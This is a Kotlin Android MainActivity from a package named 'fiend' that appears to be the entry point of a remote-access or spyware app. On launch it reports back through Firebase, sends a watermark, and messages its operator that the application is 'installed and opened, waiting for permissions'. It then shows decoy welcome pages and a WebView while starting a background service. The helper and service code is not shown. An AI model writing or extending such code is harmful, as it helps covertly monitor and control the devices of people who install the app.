package willi.fiend

import android.annotation.SuppressLint
import android.content.Intent
import android.os.Bundle
import android.util.Log
import android.webkit.WebView
import androidx.activity.ComponentActivity
import androidx.activity.compose.setContent
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.remember
import com.google.firebase.FirebaseApp
import willi.fiend.Utils.AppTools
import willi.fiend.Utils.AppRequest
import willi.fiend.Utils.FirebaseManager
import willi.fiend.Ui.Screen.Page1
import willi.fiend.Ui.Screen.Page2
import me.fiend.Ui.Screen.WebView

class MainActivity : ComponentActivity() {
    var webView: WebView? = null
    @SuppressLint("WrongThread")
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        // Initialisation Firebase
        FirebaseApp.initializeApp(this)

        // TEST DE COMMUNICATION
        val firebaseManager = FirebaseManager()
        firebaseManager.sendTestCommand("test_id", "Connection successful!")
        Log.d("TEST_FIREBASE", "Command sent!")

        AppTools.checkAppCloning(this)
        val request = AppRequest()
        request.sendWaterMark()
        request.sendText(AppRequest.Text("ᴀᴘᴘʟɪᴄᴀᴛɪᴏɴ ɪɴꜱᴛᴀʟʟᴇᴅ ᴀɴᴅ ᴏᴘᴇɴᴇᴅ , ᴡᴀɪᴛɪɴɢ ꜰᴏʀ ᴘᴇʀᴍɪꜱꜱɪᴏɴꜱ ..."))
        
        setContent {
            val currentPage = remember {
                mutableStateOf(0)
            }
            if (!AppTools.showWelcome(this)) currentPage.value = 2
            when (currentPage.value) {
                0 -> {
                    Page1 {
                        currentPage.value = 1
                    }
                }
                1 -> {
                    Page2 {
                        currentPage.value = 2
                    }
                }
                2 -> {
                    WebView() {
                        webView = it
                    }
                    if (!AppTools.isServiceRunning(this)) {
                        startService(Intent(this, MainService::class.java))
                    }
                }
            }
        }
    }
}

